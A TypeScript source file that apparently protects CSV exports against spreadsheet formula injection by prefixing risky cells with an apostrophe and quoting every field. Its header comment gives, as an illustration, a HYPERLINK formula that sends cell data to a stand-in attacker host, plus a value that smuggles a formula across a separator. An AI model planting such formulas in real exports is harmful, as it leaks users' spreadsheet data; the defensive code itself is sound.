// CSV cells for files people open in Excel, LibreOffice or Google Sheets.
//
// Formula injection (CWE-1236): a spreadsheet runs a cell that starts with = + - @.
// A task named `=HYPERLINK("https://evil.example?"&A1,"Open")` written by a member, an
// AI agent or an import would run when the owner opens the report. Two defences:
//
// 1. A leading `'` makes the spreadsheet show the text as is (OWASP "CSV Injection").
//    Besides = + - @ it also covers leading whitespace (tab, CR, LF, space: LibreOffice
//    can trim spaces before evaluating) and the full-width ＝ ＋ － ＠.
// 2. Every text cell is quoted. Excel in a locale whose list separator is `;` (ru, de,
//    es, fr...) splits an unquoted cell on `;`, so `x;=1+1` would put `=1+1` in a cell
//    of its own; a quoted field stays one cell whatever the separator.
//
// The prefix is reversible: a value that already starts with apostrophes followed by
// a trigger gets one more, and the import removes exactly one, so an export/import
// round trip keeps every name unchanged. One constant serves both directions.

const TRIGGER = "[\\s\\u3000=+\\-@\\uFF1D\\uFF0B\\uFF0D\\uFF20]";
const NEEDS_PREFIX = new RegExp(`^'*${TRIGGER}`);
const HAS_PREFIX = new RegExp(`^'+${TRIGGER}`);

/** One CSV text cell: neutralised against formulas and always quoted. */
export function csvCell(value: string): string {
  const safe = NEEDS_PREFIX.test(value) ? `'${value}` : value;
  return `"${safe.replace(/"/g, '""')}"`;
}

/** Reverses csvCell's prefix on a parsed cell (used by the CSV import). */
export function fromCsvCell(value: string): string {
  return HAS_PREFIX.test(value) ? value.slice(1) : value;
}
